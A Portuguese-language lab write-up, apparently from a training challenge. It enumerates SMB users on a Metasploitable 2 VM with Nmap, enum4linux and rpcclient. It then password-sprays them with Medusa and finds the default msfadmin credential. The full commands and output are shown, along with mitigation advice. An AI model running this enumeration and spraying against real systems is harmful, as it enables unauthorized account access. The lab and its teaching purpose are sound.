# 04 — Enumeração de usuários e Password Spraying SMB

## Objetivo

Enumerar contas publicadas pelo serviço SMB do Metasploitable 2 e executar um teste de password spraying controlado com o módulo `smbnt` do Medusa.

## Ambiente

- Alvo: Metasploitable 2.
- IP: `192.168.56.102`.
- SMB: TCP 139 e 445.
- Samba identificado: `3.0.20-Debian`.
- Ferramentas: Nmap, enum4linux, rpcclient, Medusa 2.3 e smbclient.

## 1. Reconhecer SMB

```bash
nmap --script smb-protocols,smb-security-mode,smb-os-discovery -p 139,445 192.168.56.102
```

Resultados observados:

- Portas `139/tcp` e `445/tcp` abertas.
- Samba `3.0.20-Debian`.
- SMBv1 / NT LM 0.12 disponível.
- Assinatura de mensagens SMB desabilitada.

## 2. Enumerar compartilhamentos e usuários

Listagem de compartilhamentos sem credenciais:

```bash
smbclient -L //192.168.56.102/ -N
```

A listagem retornou `print$`, `tmp`, `opt`, `IPC$` e `ADMIN$`.

Enumeração de usuários:

```bash
enum4linux -U 192.168.56.102 | tee 01-enumeracao-smb.txt
```

A enumeração foi complementada com RPC:

```bash
rpcclient -U "" -N 192.168.56.102 -c 'enumdomusers' | tee 01-rpc-users.txt

grep -oP 'user:\[\K[^]]+' 01-enumeracao-smb.txt | sort -u > wordlists/usuarios-smb.txt
```

A lista resultante foi organizada em `wordlists/usuarios-smb.txt` (execute a preparação a partir da raiz do repositório). A enumeração identificou 35 contas, incluindo `msfadmin`, `user`, `root`, `postgres`, `ftp` e contas de serviço.

## 3. Password Spraying com Medusa

Foi usada uma única senha candidata (`msfadmin`) contra a lista enumerada de 35 usuários. Na execução registrada, a senha foi passada diretamente pelo parâmetro `-p`; o arquivo de uma linha `wordlists/senha-smb-spray.txt` foi incluído como referência para reprodução:

```powershell
medusa -h 192.168.56.102 -U wordlists/usuarios-smb.txt -p 'msfadmin' -M smbnt -t 1 -v 6 -O 02-password-spraying-smb.txt
```

Resultado observado:

```text
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102
User: msfadmin
Password: msfadmin [SUCCESS]
(ADMIN$ - Access Allowed)
```

O resultado demonstra que, entre as 35 contas enumeradas, a credencial testada foi aceita para `msfadmin`.

## 4. Validar a credencial

A autenticação foi validada manualmente com:

```bash
smbclient -L //192.168.56.102 -U msfadmin
```

Após informar a senha do laboratório, o cliente listou os compartilhamentos SMB. A captura correspondente está na pasta `diagnostico` porque também mostra uma tentativa inicial que falhou antes da execução bem-sucedida.

## 5. Recomendações de mitigação

- Desabilitar SMBv1 e manter versões SMB suportadas e atualizadas.
- Desabilitar Guest e acesso anônimo quando não forem necessários.
- Aplicar princípio do menor privilégio nos compartilhamentos.
- Habilitar assinatura SMB conforme a compatibilidade do ambiente.
- Usar senhas fortes e exclusivas; remover credenciais padrão.
- Aplicar monitoramento, alertas e controles contra password spraying, considerando padrões de tentativas distribuídas entre várias contas.
- Restringir SMB por firewall às redes e hosts que realmente precisam do serviço.

## Evidências

### Sucesso

- `01-nmap-smb-protocolos-e-seguranca.webp` — portas, protocolo e segurança SMB identificados.
- `02-smbclient-compartilhamentos-anonimos.webp` — listagem de compartilhamentos.
- `03-enum4linux-lista-de-usuarios-parte-1.webp` — saída de enumeração.
- `04-rpcclient-enumeracao-de-usuarios.webp` — enumeração RPC de usuários.
- `05-lista-final-35-usuarios.webp` — arquivo/lista final com 35 usuários.
- `06-medusa-password-spraying-account-found.webp` — `ACCOUNT FOUND` para `msfadmin`.

### Diagnóstico

- `01-tentativa-inicial-e-validacao-manual-smb.webp` — a captura registra uma tentativa inicial com `NT_STATUS_LOGON_FAILURE` e a validação manual posterior que listou os compartilhamentos. O resultado válido do spraying está na evidência 06 da pasta sucesso.

## Observação

A enumeração anônima de compartilhamentos foi documentada como evidência complementar. O critério de conclusão do cenário SMB do desafio é a enumeração de usuários, o password spraying e a validação da credencial encontrada.
